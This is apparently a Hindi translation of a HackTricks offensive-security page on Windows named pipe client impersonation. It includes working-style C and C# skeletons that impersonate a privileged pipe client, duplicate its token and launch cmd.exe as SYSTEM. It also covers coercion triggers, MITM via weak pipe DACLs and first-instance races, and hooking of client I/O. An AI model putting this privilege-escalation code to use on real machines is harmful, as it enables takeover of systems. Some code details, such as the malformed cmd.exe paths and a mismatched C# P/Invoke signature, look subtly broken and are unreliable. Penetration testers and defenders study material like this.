# <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>नेम्ड पाइप क्लाइंट प्रतिरूपण

{{#include ../../banners/hacktricks-training.md}}

नेम्ड पाइप क्लाइंट प्रतिरूपण एक स्थानीय विशेषाधिकार-वृद्धि तकनीक है, जो नेम्ड पाइप सर्वर थ्रेड को उससे जुड़ने वाले क्लाइंट का सुरक्षा संदर्भ अपनाने देती है। व्यवहार में, SeImpersonatePrivilege के साथ कोड चला सकने वाला हमलावर किसी विशेषाधिकार-प्राप्त क्लाइंट (जैसे, SYSTEM सेवा) को हमलावर-नियंत्रित पाइप से जुड़ने के लिए बाध्य कर सकता है और ImpersonateNamedPipeClient कॉल कर सकता है, परिणामी टोकन को प्राथमिक टोकन में डुप्लिकेट कर सकता है और क्लाइंट के रूप में एक प्रक्रिया शुरू कर सकता है (अक्सर NT AUTHORITY\SYSTEM)।<sup>[[2]](#references)</sup>

यह पृष्ठ मुख्य तकनीक पर केंद्रित है। SYSTEM को आपके पाइप से जुड़ने के लिए बाध्य करने वाली शुरू से अंत तक की एक्सप्लॉइट श्रृंखलाओं के लिए, नीचे संदर्भित Potato परिवार के पृष्ठ देखें।

## <span class="translation-source-anchor" id="tldr"></span>संक्षेप में
- एक नेम्ड पाइप बनाएँ: \\.\pipe\<random> और कनेक्शन की प्रतीक्षा करें।
- किसी विशेषाधिकार-प्राप्त घटक को इससे कनेक्ट कराएँ (spooler/DCOM/EFSRPC/आदि)।
- पाइप से कम-से-कम एक संदेश पढ़ें, फिर ImpersonateNamedPipeClient कॉल करें।
- वर्तमान थ्रेड से प्रतिरूपण टोकन खोलें, DuplicateTokenEx(TokenPrimary) का उपयोग करें और SYSTEM प्रक्रिया पाने के लिए CreateProcessWithTokenW/CreateProcessAsUser चलाएँ।<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="requirements-and-key-apis"></span>आवश्यकताएँ और मुख्य API
- कॉल करने वाली प्रक्रिया/थ्रेड के लिए आमतौर पर आवश्यक विशेषाधिकार:
  - कनेक्ट करने वाले क्लाइंट का सफलतापूर्वक प्रतिरूपण करने और CreateProcessWithTokenW का उपयोग करने के लिए SeImpersonatePrivilege।
  - वैकल्पिक रूप से, SYSTEM का प्रतिरूपण करने के बाद, आप CreateProcessAsUser का उपयोग कर सकते हैं; इसके लिए SeAssignPrimaryTokenPrivilege और SeIncreaseQuotaPrivilege की आवश्यकता हो सकती है (SYSTEM का प्रतिरूपण करते समय ये उपलब्ध होते हैं)।
- उपयोग किए जाने वाले मुख्य API:<sup>[[1]](#references)[[4]](#references)</sup>
  - CreateNamedPipe / ConnectNamedPipe
  - ReadFile/WriteFile (प्रतिरूपण से पहले कम-से-कम एक संदेश पढ़ना आवश्यक है)
  - ImpersonateNamedPipeClient और RevertToSelf
  - OpenThreadToken, DuplicateTokenEx(TokenPrimary)
  - CreateProcessWithTokenW या CreateProcessAsUser
- स्थानीय स्तर पर उपयोगी कार्रवाइयाँ करने के लिए प्रतिरूपण स्तर: क्लाइंट को SecurityImpersonation की अनुमति देनी होगी (अनेक स्थानीय RPC/नेम्ड-पाइप क्लाइंट के लिए यह डिफ़ॉल्ट है)। पाइप खोलते समय क्लाइंट SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION का उपयोग करके इसे कम कर सकते हैं।<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="minimal-win32-workflow-c"></span>न्यूनतम Win32 कार्यप्रवाह (C)
```c
// Minimal skeleton (no error handling hardening for brevity)
#include <windows.h>
#include <stdio.h>

int main(void) {
    LPCSTR pipe = "\\\\.\\pipe\\evil";
    HANDLE hPipe = CreateNamedPipeA(
        pipe,
        PIPE_ACCESS_DUPLEX,
        PIPE_TYPE_MESSAGE | PIPE_READMODE_MESSAGE | PIPE_WAIT,
        1, 0, 0, 0, NULL);

    if (hPipe == INVALID_HANDLE_VALUE) return 1;

    // Wait for privileged client to connect (see Triggers section)
    if (!ConnectNamedPipe(hPipe, NULL)) return 2;

    // Read at least one message before impersonation
    char buf[4]; DWORD rb = 0; ReadFile(hPipe, buf, sizeof(buf), &rb, NULL);

    // Impersonate the last message sender
    if (!ImpersonateNamedPipeClient(hPipe)) return 3; // ERROR_CANNOT_IMPERSONATE==1368

    // Extract and duplicate the impersonation token into a primary token
    HANDLE impTok = NULL, priTok = NULL;
    if (!OpenThreadToken(GetCurrentThread(), TOKEN_ALL_ACCESS, FALSE, &impTok)) return 4;
    if (!DuplicateTokenEx(impTok, TOKEN_ALL_ACCESS, NULL, SecurityImpersonation, TokenPrimary, &priTok)) return 5;

    // Spawn as the client (often SYSTEM). CreateProcessWithTokenW requires SeImpersonatePrivilege.
    STARTUPINFOW si = { .cb = sizeof(si) }; PROCESS_INFORMATION pi = {0};
    if (!CreateProcessWithTokenW(priTok, LOGON_NETCREDENTIALS_ONLY,
                                 L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                                 0, NULL, NULL, &si, &pi)) {
        // Fallback: CreateProcessAsUser after you already impersonated SYSTEM
        CreateProcessAsUserW(priTok, L"C\\\\Windows\\\\System32\\\\cmd.exe", NULL,
                             NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi);
    }

    RevertToSelf(); // Restore original context
    return 0;
}
```
Notes:
- यदि ImpersonateNamedPipeClient ERROR_CANNOT_IMPERSONATE (1368) लौटाता है, तो सुनिश्चित करें कि आपने पहले पाइप से पढ़ा है और क्लाइंट ने प्रतिरूपण को Identification स्तर तक सीमित नहीं किया है।
- प्रक्रिया निर्माण के लिए उपयुक्त प्राथमिक टोकन बनाने हेतु SecurityImpersonation और TokenPrimary के साथ DuplicateTokenEx का उपयोग करना बेहतर है।

## <span class="translation-source-anchor" id="net-quick-example"></span>.NET का त्वरित उदाहरण
.NET में, NamedPipeServerStream, RunAsClient के ज़रिए प्रतिरूपण कर सकता है। प्रतिरूपण करने के बाद, थ्रेड टोकन की प्रतिलिपि बनाएँ और एक प्रक्रिया बनाएँ।
```csharp
using System; using System.IO.Pipes; using System.Runtime.InteropServices; using System.Diagnostics;
class P {
  [DllImport("advapi32", SetLastError=true)] static extern bool OpenThreadToken(IntPtr t, uint a, bool o, out IntPtr h);
  [DllImport("advapi32", SetLastError=true)] static extern bool DuplicateTokenEx(IntPtr e, uint a, IntPtr sd, int il, int tt, out IntPtr p);
  [DllImport("advapi32", SetLastError=true, CharSet=CharSet.Unicode)] static extern bool CreateProcessWithTokenW(IntPtr hTok, int f, string app, string cmd, int c, IntPtr env, string cwd, ref ProcessStartInfo si, out Process pi);
  static void Main(){
    using var s = new NamedPipeServerStream("evil", PipeDirection.InOut, 1);
    s.WaitForConnection();
    // Ensure client sent something so the token is available
    s.RunAsClient(() => {
      IntPtr t; if(!OpenThreadToken(Process.GetCurrentProcess().Handle, 0xF01FF, false, out t)) return; // TOKEN_ALL_ACCESS
      IntPtr p; if(!DuplicateTokenEx(t, 0xF01FF, IntPtr.Zero, 2, 1, out p)) return; // SecurityImpersonation, TokenPrimary
      var psi = new ProcessStartInfo("C\\Windows\\System32\\cmd.exe");
      Process pi; CreateProcessWithTokenW(p, 2, null, null, 0, IntPtr.Zero, null, ref psi, out pi);
    });
  }
}
```

## <span class="translation-source-anchor" id="common-triggerscoercions-to-get-system-to-your-pipe"></span>आपकी पाइप से SYSTEM को कनेक्ट कराने के सामान्य ट्रिगर/मजबूर करने के तरीके
ये तकनीकें विशेषाधिकार-प्राप्त सेवाओं को आपकी नामित पाइप से कनेक्ट होने के लिए मजबूर करती हैं, ताकि आप उनका प्रतिरूपण कर सकें:
- Print Spooler RPC ट्रिगर (PrintSpoofer)
- DCOM सक्रियण/NTLM रिफ्लेक्शन के वैरिएंट (RoguePotato/JuicyPotato[NG], GodPotato)
- EFSRPC पाइप (EfsPotato/SharpEfsPotato)

विस्तृत उपयोग और संगतता यहाँ देखें:

-
{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}
-
{{#ref}}
juicypotato.md
{{#endref}}

अगर आपको किसी सेवा ट्रिगर से SYSTEM प्रक्रिया शुरू करने के लिए पाइप बनाने और प्रतिरूपण करने का पूरा उदाहरण चाहिए, तो देखें:

-
{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}
-
{{#ref}}
service-triggers.md
{{#endref}}

## <span class="translation-source-anchor" id="named-pipe-ipc-abuse--mitm-acls-first-instance-races-client-hooking"></span>नामित पाइप IPC का दुरुपयोग और MITM (ACL, फ़र्स्ट-इंस्टेंस रेस, क्लाइंट हुकिंग)

जब कोई विशेषाधिकार-प्राप्त सेवा और कम विशेषाधिकार वाली प्रक्रिया `\\.\pipe\...` के ज़रिए संवाद करें, तो पाइप को किसी अन्य अविश्वसनीय IPC सीमा की तरह मानें। पारंपरिक सर्वर-साइड प्रतिरूपण के अलावा, कमज़ोर पाइप ACL, असुरक्षित निर्माण फ़्लैग और क्लाइंट-साइड के भरोसे से जुड़े निर्णय—ये सभी स्थानीय विशेषाधिकार-वृद्धि के तरीके बन सकते हैं।<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-candidate-pipes-first"></span>पहले संभावित पाइपों की सूची बनाएँ
- PowerShell से पाइपों की सूची तुरंत देखें: `Get-ChildItem \\.\pipe\`
- Sysinternals का `pipelist64.exe` इंस्टेंस की संख्या और सिंगल-इंस्टेंस पाइप पहचानने में उपयोगी है।
- `SYSTEM` के रूप में चलने वाली सेवाओं द्वारा इस्तेमाल किए गए नामों को प्राथमिकता दें, खासकर हेल्पर, अपडेटर, लॉन्चर और UI ब्रोकर।

### <span class="translation-source-anchor" id="mitm-via-permissive-dacls-and-extra-pipe-instances"></span>अनुमतिपूर्ण DACL और अतिरिक्त पाइप इंस्टेंस के ज़रिए MITM
- विशेषाधिकार-प्राप्त सर्वर से संवाद कर सकने वाली कोई भी प्रक्रिया उसके प्रोटोकॉल को पहले से फ़ज़ कर सकती है और विशेषाधिकार-प्राप्त क्रियाओं की तलाश कर सकती है।<sup>[[7]](#references)</sup>
- ज़्यादा दिलचस्प स्थिति तब होती है जब DACL पाइप ऑब्जेक्ट पर `FILE_GENERIC_WRITE`/`GENERIC_WRITE` की अनुमति देता है। नामित पाइपों पर इसमें अप्रत्यक्ष रूप से `FILE_CREATE_PIPE_INSTANCE` शामिल होता है (`FILE_APPEND_DATA` का बिट भी यही होता है), इसलिए हमलावर उसी नाम से एक और सर्वर इंस्टेंस बना सकता है।
- चूँकि इंस्टेंस FIFO क्रम में मिलाए जाते हैं, हमलावर द्वारा बनाए गए और वैध इंस्टेंस आपस में मिल सकते हैं: `CreateNamedPipe` से एक नकली इंस्टेंस बनाएँ, फिर उसी पाइप नाम को `CreateFile` से खोलें, और किसी वास्तविक क्लाइंट के नकली सर्वर इंस्टेंस से जुड़ने की प्रतीक्षा करें।
- नतीजा: मूल सर्वर प्रक्रिया का स्वामित्व लिए बिना विशेषाधिकार-प्राप्त IPC को देखा, संशोधित, रिले या असमकालित किया जा सकता है।

### <span class="translation-source-anchor" id="first-instance-race-on-pipe-security-descriptors"></span>पाइप सुरक्षा विवरणों पर फ़र्स्ट-इंस्टेंस रेस
- `lpSecurityAttributes` केवल तभी DACL निर्धारित करता है जब किसी पाइप नाम का पहला इंस्टेंस बनाया जाता है।<sup>[[4]](#references)[[7]](#references)</sup>
- यदि कोई विशेषाधिकार-प्राप्त सेवा देर से शुरू होती है और `FILE_FLAG_FIRST_PIPE_INSTANCE` का उपयोग नहीं करती, तो हमलावर अनुमतिपूर्ण DACL के साथ पाइप नाम पहले से बना सकता है, फिर सेवा को हमलावर द्वारा चुने गए सुरक्षा संदर्भ में बाद के इंस्टेंस बनाने दे सकता है।
- इससे सेवा का स्टार्टअप रेस कंडीशन बन जाता है: पहली इंस्टेंस पर कब्ज़ा करें, फिर कमजोर ACL का उपयोग करके बाद के क्लाइंट से कनेक्ट करें या उनका MITM करें।
- रक्षकों के लिए शमन उपाय और हमलावरों के लिए समीक्षा का एक अहम बिंदु: जाँचें कि `CreateNamedPipe(..., dwOpenMode, ...)` में `FILE_FLAG_FIRST_PIPE_INSTANCE` शामिल है या नहीं। यदि नहीं, तो सेवा शुरू होने से पहले पाइप बनाने की कोशिश करें।

### <span class="translation-source-anchor" id="pidsignature-checks-are-hardening-not-a-boundary"></span>PID/हस्ताक्षर जाँच सुरक्षा-कठोरता है, सुरक्षा सीमा नहीं
- कुछ उत्पाद कनेक्ट हो रहे क्लाइंट के `GetNamedPipeClientProcessId`, प्रोसेस इमेज पाथ या Authenticode हस्ताक्षरकर्ता की जाँच करके पहुँच सीमित करने की कोशिश करते हैं।<sup>[[7]](#references)</sup>
- यह तभी तक मददगार है जब तक आप वैध क्लाइंट में इंजेक्ट न कर दें: विश्वसनीय प्रोसेस के भीतर पहुँचते ही आपको वही PID/इमेज/हस्ताक्षर संदर्भ मिल जाता है जिसकी सर्वर अपेक्षा करता है।
- विभाजित डेस्कटॉप ऐप्स के लिए, `SYSTEM` सेवा पर सीधे हमला करने की तुलना में कम-विशेषाधिकार वाले UI/हेल्पर प्रोसेस को इंस्ट्रूमेंट करना अक्सर आसान होता है।

### <span class="translation-source-anchor" id="hook-the-client-according-to-its-io-model"></span>क्लाइंट को उसके I/O मॉडल के अनुसार हुक करें
- सिंक्रोनस I/O: सिस्टम कॉल द्वारा बफ़र का उपयोग किए जाने से पहले `NtWriteFile` को इंटरसेप्ट करें, और लौटने के बाद `NtReadFile` का निरीक्षण/पैच करें।<sup>[[7]](#references)</sup>
- ओवरलैप्ड I/O: `NtReadFile` में दिखे `OVERLAPPED`/`IoStatusBlock` को सहेजें, फिर `GetOverlappedResult` के पूरा होने या संबंधित वेट के पूरा होने के बाद बफ़र का निरीक्षण करें।
- कम्प्लीशन पोर्ट: `GetQueuedCompletionStatus` `NtRemoveIoCompletion` तक पहुँचता है; लौटाया गया `ApcContext` मूल रीड में इस्तेमाल हुए `OVERLAPPED` से जुड़ता है। अब भरे हुए बफ़र को खोजने के लिए यही सही आधार है।
- कम्प्लीशन रूटीन (`ReadFileEx`): कम्प्लीशन कॉलबैक APC के रूप में भेजा जाता है। यदि आप लौटाए गए डेटा में छेड़छाड़ करना या सिंथेटिक जवाब डालना चाहते हैं, तो असली कम्प्लीशन रूटीन को हुक करें; और कस्टम इंजेक्शन के लिए, एक-आर्ग्युमेंट वाला `QueueUserAPC` डिस्पैचर इस्तेमाल करें, जो रूटीन के अपेक्षित 3 आर्ग्युमेंट फिर से बनाता है।<sup>[[5]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="tooling-notes"></span>टूलिंग संबंधी नोट्स
- [pipetap](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/) इंजेक्ट की गई हेल्पर DLL के ज़रिए नेम्ड-पाइप ट्रैफ़िक को प्रॉक्सी करता है और संपादन/रीप्ले के लिए Burp जैसा वर्कफ़्लो देता है।<sup>[[6]](#references)</sup>
- [thats_no_pipe](https://github.com/synacktiv/thats_no_pipe) Frida-आधारित तरीका अपनाता है और `NtReadFile`/`NtWriteFile` तथा ऊपर बताए गए एसिंक/कम्प्लीशन पिवट को हुक करने पर ध्यान देता है, फिर ट्रैफ़िक को WebSocket-समर्थित संपादन वर्कफ़्लो तक भेजता है।<sup>[[7]](#references)[[8]](#references)</sup>

```bash
pip install pipetap
```

```python
import pipetap
client = pipetap.Client(("127.0.0.1", 47001))
client.write(b"OP\x00\x01...")
```

### <span class="translation-source-anchor" id="operational-considerations"></span>ऑपरेशनल पहलू
- नेम्ड पाइप की लेटेंसी कम होती है; बफ़र संपादित करते समय लंबे विराम से नाज़ुक सेवाएँ डेडलॉक हो सकती हैं।<sup>[[7]](#references)</sup>
- ओवरलैप्ड/कम्प्लीशन-पोर्ट/APC-चालित क्लाइंट के लिए साधारण `ReadFile`/`WriteFile` डिटूर से अलग हुक चाहिए।
- विश्वसनीय क्लाइंट में इंजेक्शन करना आसानी से ध्यान खींचता है और आम तौर पर इसे एक्सप्लॉइट डेवलपमेंट, प्रोटोकॉल रिवर्सिंग या स्थानीय लैब फ़ज़िंग तक सीमित रखना बेहतर है।

## <span class="translation-source-anchor" id="troubleshooting-and-gotchas"></span>समस्या-निवारण और ध्यान रखने योग्य बातें
- ImpersonateNamedPipeClient कॉल करने से पहले आपको पाइप से कम-से-कम एक संदेश पढ़ना होगा; अन्यथा आपको ERROR_CANNOT_IMPERSONATE (1368) मिलेगा।<sup>[[1]](#references)</sup>
- यदि क्लाइंट SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION के साथ कनेक्ट करता है, तो सर्वर पूरी तरह से इम्पर्सोनेट नहीं कर सकता; GetTokenInformation(TokenImpersonationLevel) के ज़रिए टोकन का इम्पर्सोनेशन स्तर जाँचें।<sup>[[3]](#references)</sup>
- CreateProcessWithTokenW के लिए कॉल करने वाले के पास SeImpersonatePrivilege होना ज़रूरी है। यदि यह ERROR_PRIVILEGE_NOT_HELD (1314) के साथ विफल हो, तो SYSTEM को इम्पर्सोनेट कर लेने के बाद CreateProcessAsUser इस्तेमाल करें।
- यदि आप पाइप को अधिक सुरक्षित बनाते हैं, तो सुनिश्चित करें कि उसका सुरक्षा डिस्क्रिप्टर लक्षित सेवा को कनेक्ट होने देता है; डिफ़ॉल्ट रूप से, \\.\pipe के अंतर्गत आने वाले पाइप सर्वर के DACL के अनुसार सुलभ होते हैं।<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Windows: ImpersonateNamedPipeClient दस्तावेज़](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-impersonatenamedpipeclient)
- [2] [ired.team: Windows नामित पाइप के ज़रिए विशेषाधिकार वृद्धि](https://ired.team/offensive-security/privilege-escalation/windows-namedpipes-privilege-escalation)
- [3] [Microsoft: नामित पाइप की सुरक्षा और पहुँच अधिकार](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-security-and-access-rights)
- [4] [Microsoft: CreateNamedPipe फ़ंक्शन](https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-createnamedpipea)
- [5] [Microsoft: पूर्णता रूटीन का उपयोग करने वाला नामित पाइप सर्वर](https://learn.microsoft.com/en-us/windows/win32/ipc/named-pipe-server-using-completion-routines)
- [6] [pipetap – Windows नामित पाइप प्रॉक्सी टूल](https://sensepost.com/blog/2025/pipetap-a-windows-named-pipe-proxy-tool/)
- [7] [Synacktiv: Windows नामित पाइप को हुक करना](https://www.synacktiv.com/en/publications/hooking-windows-named-pipes.html)
- [8] [Synacktiv: thats_no_pipe](https://github.com/synacktiv/thats_no_pipe)

{{#include ../../banners/hacktricks-training.md}}
